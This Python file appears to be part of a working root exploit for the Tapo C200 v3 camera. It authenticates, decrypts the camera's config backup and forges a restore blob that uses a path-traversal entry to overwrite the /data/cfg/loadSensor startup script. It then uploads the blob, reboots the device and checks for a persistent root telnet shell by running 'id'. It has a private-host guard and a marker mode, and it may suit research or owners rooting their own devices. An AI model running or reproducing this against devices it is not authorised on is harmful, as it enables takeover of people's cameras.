    def direct_request(self, path: str, method: str = "GET", body: bytes | None = None, headers: dict | None = None, timeout: int = 15) -> dict:
        return http_request(self.host, self.direct_path(path), method, body, headers, timeout, self.scheme)

    def secure_request(self, inner: dict, timeout: int = 15):
        if self.key is None or self.iv is None or not self.cnonce:
            raise RuntimeError("securePassthrough is not available with legacy C200 v3 hash login")
        inner_json = json.dumps(inner, separators=(",", ":"))
        encrypted_inner = aes_encrypt_base64(inner_json, self.key, self.iv)
        outer_body_text = json.dumps({"method": "securePassthrough", "params": {"request": encrypted_inner}}, separators=(",", ":"))
        outer_body = outer_body_text.encode()
        tapo_tag = sha256_hex(sha256_hex(self.pwd_hash + self.cnonce) + outer_body_text + str(self.seq))
        response = http_request(
            self.host,
            f"/stok={self.stok}/ds",
            "POST",
            outer_body,
            {"Content-Type": "application/json", "Seq": str(self.seq), "Tapo_tag": tapo_tag},
            timeout,
            self.scheme,
        )
        self.seq += 1
        secure = json.loads(response["body"].decode())
        if not secure.get("result", {}).get("response"):
            return secure
        return json.loads(aes_decrypt_base64(secure["result"]["response"], self.key, self.iv))


def password_hash_from_inputs() -> str:
    env_hash = os.environ.get("TAPO_PASSWORD_SHA256")
    if env_hash:
        if not re.fullmatch(r"[0-9a-fA-F]{64}", env_hash):
            raise RuntimeError("TAPO_PASSWORD_SHA256 must be 64 hex characters")
        return env_hash.upper()
    password = os.environ.get("TAPO_PASSWORD")
    if password is None:
        password = getpass.getpass("Tapo password: ")
    if not password:
        raise RuntimeError("Password cannot be empty")
    return sha256_hex(password)


def find_scalar_key(value, keys: set[str]) -> str | None:
    if isinstance(value, dict):
        for key, child in value.items():
            if key in keys and not isinstance(child, (dict, list)):
                return str(child)
        for child in value.values():
            found = find_scalar_key(child, keys)
            if found is not None:
                return found
    elif isinstance(value, list):
        for child in value:
            found = find_scalar_key(child, keys)
            if found is not None:
                return found
    return None


def write_json(path: Path, value) -> None:
    path.write_text(json.dumps(value, indent=2) + "\n", encoding="utf-8")


def discover_dev_name(session: TapoSession, out_dir: Path, skip_download: bool) -> str | None:
    if not skip_download:
        try:
            response = session.direct_request("/admin/system/download_conf", timeout=30)
            (out_dir / "download_conf.response.bin").write_bytes(response["body"])
            write_json(out_dir / "download_conf.http.json", {
                "status": response["status"],
                "headers": response["headers"],
                "bytes": len(response["body"]),
                "first32": response["body"][:32].hex(),
            })
            if response["status"] == 200 and len(response["body"]) % 8 == 0:
                unpacked = decrypt_restore_blob(response["body"])
                (out_dir / "download_conf.plain.bin").write_bytes(unpacked["plain"])
                (out_dir / "download_conf.bundle.txt").write_bytes(unpacked["bundle"])
                write_json(out_dir / "download_conf.meta.json", {
                    "devName": unpacked["devName"],
                    "storedMd5": unpacked["storedMd5"],
                    "actualMd5": unpacked["actualMd5"],
                    "md5Ok": unpacked["md5Ok"],
                    "entries": unpacked["entries"],
                })
                if unpacked["md5Ok"] and unpacked["devName"]:
                    return str(unpacked["devName"])
        except Exception as err:
            print(f"download_conf discovery failed: {err}", file=sys.stderr)

    probes = [
        {"method": "getDeviceInfo", "params": {}},
        {"method": "multipleRequest", "params": {"requests": [{"method": "getDeviceInfo", "params": {}}]}},
        {"method": "get", "device_info": {"name": ["device_name"]}},
    ]
    for probe in probes:
        try:
            response = session.secure_request(probe)
            found = find_scalar_key(response, {"device_name", "dev_name"})
            if found:
                write_json(out_dir / "dev_name.probe.json", {"request": probe, "response": response, "devName": found})
                return found
        except Exception:
            continue
    return None


def needs_loadsensor_base(payload: str) -> bool:
    return payload in {"shell", "both"}


def multipart_body(filename: str, data: bytes) -> tuple[bytes, str]:
    boundary = f"----c200-config-{secrets.token_hex(8)}"
    head = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="config"; filename="{Path(filename).name}"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode("utf-8")
    tail = f"\r\n--{boundary}--\r\n".encode("utf-8")
    return head + data + tail, boundary


def upload_payload(session: TapoSession, blob: bytes, mode: str, filename: str) -> dict:
    if mode == "raw":
        body = blob
        headers = {"Content-Type": "application/octet-stream"}
    elif mode == "multipart":
        body, boundary = multipart_body(filename, blob)
        headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
    else:
        raise ValueError("--upload-mode must be raw or multipart")
    response = session.direct_request("/admin/system/upload_conf", "POST", body, headers, timeout=45)
    text = response["body"].decode("utf-8", "replace")
    json_response = None
    error_code = None
    try:
        json_response = json.loads(text)
        if isinstance(json_response, dict):
            error_code = json_response.get("error_code")
            if isinstance(error_code, str) and re.fullmatch(r"-?\d+", error_code):
                error_code = int(error_code)
    except json.JSONDecodeError:
        pass
    return {
        "status": response["status"],
        "headers": response["headers"],
        "requestBytes": len(body),
        "responseBytes": len(response["body"]),
        "responseFirst512": text[:512],
        "responseHexFirst64": response["body"][:64].hex(),
        "jsonResponse": json_response,
        "errorCode": error_code,
    }


def try_reboot(session: TapoSession) -> list[dict]:
    attempts = [
        {"method": "multipleRequest", "params": {"requests": [{"method": "rebootDevice", "params": {}}]}},
        {"method": "rebootDevice", "params": {}},
        {"method": "do", "system": {"reboot": {}}},
    ]
    results = []
    for request in attempts:
        try:
            response = session.secure_request(request, timeout=5)
            results.append({"request": request, "response": response})
            if isinstance(response, dict) and response.get("error_code") == 0:
                break
        except Exception as err:
            results.append({"request": request, "error": str(err)})
            break
    return results


def wait_for_tcp(host: str, port: int, timeout_s: float) -> bool:
    deadline = time.monotonic() + timeout_s
    while time.monotonic() < deadline:
        remaining = max(0.1, min(2.0, deadline - time.monotonic()))
        try:
            with socket.create_connection((host, port), timeout=remaining):
                return True
        except OSError:
            time.sleep(min(1.0, max(0.0, deadline - time.monotonic())))
    return False


def open_telnet(host: str, port: int) -> int:
    for command in (["telnet", host, str(port)], ["nc", host, str(port)]):
        try:
            return subprocess.call(command)
        except FileNotFoundError:
            continue
    print(f"No telnet/nc client found. Connect manually to {host}:{port}.")
    return 1


def probe_port_for_payload(payload: str, telnet_port: int) -> int:
    return 23 if payload == "marker" else telnet_port


def telnet_filter(sock: socket.socket, data: bytes) -> bytes:
    out = bytearray()
    i = 0
    while i < len(data):
        byte = data[i]
        if byte != TELNET_IAC:
            out.append(byte)
            i += 1
            continue
        if i + 1 >= len(data):
            break
        command = data[i + 1]
        if command == TELNET_IAC:
            out.append(TELNET_IAC)
            i += 2
            continue
        if command in (TELNET_DO, TELNET_DONT, TELNET_WILL, TELNET_WONT):
            if i + 2 >= len(data):
                break
            option = data[i + 2]
            reply = TELNET_WONT if command in (TELNET_DO, TELNET_DONT) else TELNET_DONT
            try:
                sock.sendall(bytes([TELNET_IAC, reply, option]))
            except OSError:
                pass
            i += 3
            continue
        if command == TELNET_SB:
            end = data.find(bytes([TELNET_IAC, TELNET_SE]), i + 2)
            if end == -1:
                break
            i = end + 2
            continue
        i += 2
    return bytes(out)


def telnet_read(sock: socket.socket, seconds: float) -> str:
    deadline = time.monotonic() + seconds
    chunks = []
    while time.monotonic() < deadline:
        sock.settimeout(max(0.05, min(0.5, deadline - time.monotonic())))
        try:
            data = sock.recv(4096)
        except socket.timeout:
            continue
        except OSError:
            break
        if not data:
            break
        filtered = telnet_filter(sock, data)
        if filtered:
            chunks.append(filtered)
    return b"".join(chunks).decode("utf-8", errors="replace")


def telnet_send_line(sock: socket.socket, line: str) -> None:
    sock.sendall(line.encode("utf-8") + b"\r\n")


def telnet_wait_for(sock: socket.socket, patterns: tuple[str, ...], timeout_s: float) -> tuple[bool, str]:
    deadline = time.monotonic() + timeout_s
    text = ""
    lowered_patterns = tuple(pattern.lower() for pattern in patterns)
    while time.monotonic() < deadline:
        text += telnet_read(sock, min(0.5, max(0.05, deadline - time.monotonic())))
        lowered = text.lower()
        if any(pattern in lowered for pattern in lowered_patterns):
            return True, text
    return False, text


def verify_root_login_on_socket(sock: socket.socket, root_password: str | None, expect_login: bool) -> bool:
    banner = telnet_read(sock, 1.0)
    lowered_banner = banner.lower()
    if expect_login or "login:" in lowered_banner or "password:" in lowered_banner:
        if not root_password:
            print("Telnet is asking for a login, but no root password was supplied.")
            return False
        if "login:" not in lowered_banner:
            telnet_send_line(sock, "")
            found, extra = telnet_wait_for(sock, ("login:",), 8.0)
            banner += extra
            if not found:
                print("Did not see a telnet login prompt.")
                return False
        telnet_send_line(sock, "root")
        found, password_text = telnet_wait_for(sock, ("password:",), 8.0)
        if not found:
            print("Did not see a telnet password prompt.")
            return False
        telnet_send_line(sock, root_password)
        banner += password_text + telnet_read(sock, 1.0)
    else:
        telnet_send_line(sock, "")
        banner += telnet_read(sock, 0.5)

    telnet_send_line(sock, "id")
    output = banner + telnet_read(sock, 4.0)
    if "uid=0" in output:
        print("Root verification succeeded: `id` returned uid=0.")
        return True
    if "login incorrect" in output.lower():
        print("Root verification failed: telnet reported an incorrect login.")
    else:
        print("Root verification failed: `id` did not return uid=0.")
    return False


def wait_for_root_login(host: str, port: int, timeout_s: float, root_password: str | None, expect_login: bool) -> bool:
    deadline = time.monotonic() + timeout_s
    last_error = None
    while time.monotonic() < deadline:
        remaining = max(0.1, min(2.0, deadline - time.monotonic()))
        try:
            with socket.create_connection((host, port), timeout=remaining) as sock:
                print(f"Port {port} is open.")
                sock.settimeout(0.5)
                return verify_root_login_on_socket(sock, root_password, expect_login)
        except OSError as err:
            last_error = err
            time.sleep(min(1.0, max(0.0, deadline - time.monotonic())))
    if last_error:
        print(f"Root verification failed while talking to telnet: {last_error}")
    return False


def probe_telnet(
    host: str,
    payload: str,
    telnet_port: int,
    timeout_s: float,
    open_client: bool,
    probe_port_override: int | None = None,
    verify_root: bool = False,
    root_password: str | None = None,
) -> int:
    probe_port = probe_port_override or probe_port_for_payload(payload, telnet_port)
    timeout_label = f"{timeout_s:.1f}" if timeout_s < 10 else f"{timeout_s:.0f}"
    print(f"Waiting for TCP {host}:{probe_port} for up to {timeout_label}s...")
    if verify_root:
        if not wait_for_root_login(host, probe_port, timeout_s, root_password, probe_port == 23):
            return 1
        if open_client:
            return open_telnet(host, probe_port)
        return 0
    if wait_for_tcp(host, probe_port, timeout_s):
        print(f"Port {probe_port} is open.")
        if open_client:
            return open_telnet(host, probe_port)
        return 0
    print(f"Port {probe_port} did not open before timeout.")
    return 1


def port_number(text: str) -> int:
    try:
        value = int(text, 10)
    except ValueError:
        raise argparse.ArgumentTypeError("must be an integer") from None
    if not (1 <= value <= 65535):
        raise argparse.ArgumentTypeError("must be between 1 and 65535")
    return value


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Authenticated Tapo C200 v3 config-restore root-path tester.")
    parser.add_argument("--host", help="Target C200 v3 IP/host. Prompts if omitted.")
    parser.add_argument("--user", default="admin", help="Tapo username. Default: admin.")
    parser.add_argument("--scheme", choices=["auto", "https", "http"], default="auto", help="HTTP scheme for Tapo requests. Default: auto; use http for local QEMU/uhttpd tests.")
    parser.add_argument("--dev-name", help="device_info.info.device_name. If omitted, the script tries download_conf first.")
    parser.add_argument("--skip-download", action="store_true", help="Do not try download_conf to discover --dev-name.")
    parser.add_argument("--payload", choices=["marker", "shell", "both", "custom-script"], default="marker", help="Payload to build. Default: marker.")
    parser.add_argument("--script-file", type=Path, help="Script body for --payload custom-script; written to /data/cfg/loadSensor.")
    parser.add_argument("--base-loadsensor-file", type=Path, help="Override the bundled C200 v3 /data/cfg/loadSensor base for --payload shell/both.")
    parser.add_argument("--telnet-port", type=port_number, default=2323, help="Port for the loadSensor shell payload. Default: 2323.")
    parser.add_argument("--upload-mode", choices=["raw", "multipart"], default="multipart", help="POST body style for upload_conf. Default: multipart, as used by C200 v3 uhttpd.")
    parser.add_argument("--out-dir", type=Path, help="Directory for generated payloads and response logs.")
    parser.add_argument("--no-upload", action="store_true", help="Build payload locally but do not upload it.")
    parser.add_argument("--reboot", action="store_true", help="Try authenticated reboot after upload. Power cycling from the app is another option.")
    parser.add_argument("--probe", action="store_true", help="Probe the expected telnet TCP port after upload/reboot.")
    parser.add_argument("--probe-only", action="store_true", help="Only probe/open telnet; do not log in, build, or upload.")
    parser.add_argument("--probe-port", type=port_number, help="Override the telnet port used by --probe or --probe-only.")
    parser.add_argument("--probe-timeout", type=float, default=120.0, help="Seconds to wait for telnet port when probing.")
    parser.add_argument("--verify-root-login", action="store_true", help="After telnet opens, run `id` over telnet and require uid=0.")
    parser.add_argument("--open-telnet", action="store_true", help="Open telnet/nc when the probe succeeds.")
    parser.add_argument("--allow-non-private", action="store_true", help="Allow a non-RFC1918 target host.")
    parser.add_argument("--self-test", action="store_true", help="Run crypto/build self-tests and exit.")
    return parser.parse_args()


def self_test() -> None:
    key = bytes.fromhex("2b7e151628aed2a6abf7158809cf4f3c")
    plain = bytes.fromhex("6bc1bee22e409f96e93d7e117393172a")
    expected = "3ad77bb40d7a3660a89ecaf32466ef97"
    if aes_encrypt_block(plain, key_expansion(key)).hex() != expected:
        raise AssertionError("AES self-test failed")
    des_key = bytes.fromhex("133457799bbcdff1")
    des_plain = bytes.fromhex("0123456789abcdef")
    des_expected = bytes.fromhex("85e813540f0ab405")
    if des_block(des_plain, des_key) != des_expected:
        raise AssertionError("DES self-test failed")
    base_loadsensor = b"#!/bin/sh\necho original_loader\ninsmod original_sensor.ko\n"
    merged = merge_loadsensor_script(base_loadsensor, 2323)
    if (
        b"C200_ROOT_STAGE_BEGIN" not in merged
        or b"echo original_loader" not in merged
        or merge_loadsensor_script(merged, 2323) != merged
    ):
        raise AssertionError("loadSensor merge self-test failed")
    bundle, _ = build_bundle("both", 2323, None, base_loadsensor)
    if (
        b"/etc/config/../../data/cfg/loadSensor" not in bundle
        or b"C200_ROOT_STAGE_BEGIN" not in bundle
        or b"original_sensor.ko" not in bundle
    ):
        raise AssertionError("persistent loadSensor payload self-test failed")
    blob, final_bundle = build_restore_blob("TEST_DEVICE_NAME", bundle)
    unpacked = decrypt_restore_blob(blob)
    if not unpacked["md5Ok"] or unpacked["bundle"] != final_bundle or unpacked["devName"] != "TEST_DEVICE_NAME":
        raise AssertionError("restore round-trip self-test failed")


def main() -> int:
    args = parse_args()
    self_test()
    if args.self_test:
        print("Self-test passed.")
        return 0

    host = args.host or input("Camera IP/host: ").strip()
    username = args.user or input("Tapo username: ").strip()
    if not host:
        raise RuntimeError("Camera IP/host is required")
    if not username:
        raise RuntimeError("Tapo username is required")
    if not args.allow_non_private and not is_private_target(host):
        raise RuntimeError("Refusing to target a non-private host; pass --allow-non-private to override")
    if args.probe_only:
        return probe_telnet(
            host,
            args.payload,
            args.telnet_port,
            args.probe_timeout,
            args.open_telnet,
            args.probe_port,
            args.verify_root_login,
            None,
        )

    out_dir = args.out_dir or Path(f"c200_restore_stage_{time.strftime('%Y%m%d_%H%M%S')}")
    out_dir.mkdir(parents=True, exist_ok=True)

    dev_name = args.dev_name
    session = None
    if not args.no_upload or not dev_name:
        pwd_hash = password_hash_from_inputs()
        print(f"Logging in to {host} as {username}...")
        login, resolved_scheme = login_resolving_scheme(host, username, pwd_hash, args.scheme)
        session = TapoSession(host, pwd_hash, login, resolved_scheme)
        print(f"stok acquired: {session.stok[:6]}... ({resolved_scheme}, {session.auth})")
        if not dev_name:
            dev_name = discover_dev_name(session, out_dir, args.skip_download)
    if not dev_name:
        raise RuntimeError("Could not discover device name; rerun with --dev-name '<device_info.info.device_name>'")

    base_loadsensor = None
    base_loadsensor_source = None
    if needs_loadsensor_base(args.payload):
        if args.base_loadsensor_file:
            base_loadsensor = args.base_loadsensor_file.read_bytes()
            (out_dir / "loadSensor.original").write_bytes(base_loadsensor)
            base_loadsensor_source = str(args.base_loadsensor_file)
            print(f"Using base loadSensor from {args.base_loadsensor_file}.")
        else:
            base_loadsensor = C200_STOCK_LOADSENSOR
            (out_dir / "loadSensor.original").write_bytes(base_loadsensor)
            base_loadsensor_source = C200_STOCK_LOADSENSOR_SOURCE
            print("Using bundled C200 v3 stock loadSensor as the merge base.")

    bundle, entry_meta = build_bundle(args.payload, args.telnet_port, args.script_file, base_loadsensor)
    blob, final_bundle = build_restore_blob(dev_name, bundle)
    unpacked = decrypt_restore_blob(blob)
    if not unpacked["md5Ok"]:
        raise RuntimeError("internal restore payload MD5 check failed")

    payload_path = out_dir / "c200_upload_conf_payload.bin"
    bundle_path = out_dir / "c200_upload_conf_bundle.txt"
    payload_path.write_bytes(blob)
    bundle_path.write_bytes(final_bundle)
    write_json(out_dir / "c200_upload_conf_payload.meta.json", {
        "targetHost": host,
        "devName": dev_name,
        "payload": args.payload,
        "telnetPort": args.telnet_port,
        "encryptedBytes": len(blob),
        "bundleBytes": len(final_bundle),
        "bundleMd5": md5_hex(final_bundle),
        "loadSensorBase": base_loadsensor_source,
        "entries": entry_meta,
        "unpackedEntries": unpacked["entries"],
    })
    print(f"Built payload: {payload_path}")
    print(f"Device name: {dev_name!r}")
    print(f"Bundle MD5: {md5_hex(final_bundle)}")

    if args.no_upload:
        print("Dry run only; payload was not uploaded.")
        if args.reboot:
            print("--reboot ignored because --no-upload was used.")
        if not (args.probe or args.open_telnet):
            return 0
    else:
        assert session is not None
        print(f"Uploading to /admin/system/upload_conf using {args.upload_mode} mode...")
        upload_result = upload_payload(session, blob, args.upload_mode, payload_path.name)
        write_json(out_dir / "upload_conf.result.json", upload_result)
        print(f"upload_conf HTTP {upload_result['status']}; response: {upload_result['responseFirst512']!r}")
        if not (200 <= int(upload_result["status"]) < 300):
            raise RuntimeError(f"upload_conf returned HTTP {upload_result['status']}; see {out_dir / 'upload_conf.result.json'}")
        if upload_result.get("errorCode") not in (None, 0):
            raise RuntimeError(f"upload_conf returned error_code {upload_result['errorCode']}; see {out_dir / 'upload_conf.result.json'}")

        if args.reboot and session.auth == "legacy-hash":
            print("Authenticated reboot needs securePassthrough, which is unavailable with legacy C200 v3 hash login; reboot or power-cycle from the app.")
        elif args.reboot:
            print("Trying authenticated reboot...")
            reboot_result = try_reboot(session)
            write_json(out_dir / "reboot.result.json", reboot_result)
            print(json.dumps(reboot_result[-1], indent=2))

    if args.probe or args.open_telnet:
        return probe_telnet(
            host,
            args.payload,
            args.telnet_port,
            args.probe_timeout,
            args.open_telnet,
            args.probe_port,
            args.verify_root_login,
            None,
        )

    print("If the payload uploaded successfully, reboot/power-cycle the camera to trigger CET startup.")
    if args.payload == "marker":
        print("Marker mode expects stock telnet on port 23, likely with the firmware's normal login behavior.")
    else:
        print(f"Shell mode expects a root /bin/ash telnet shell on port {args.telnet_port} after CET executes /data/cfg/loadSensor.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
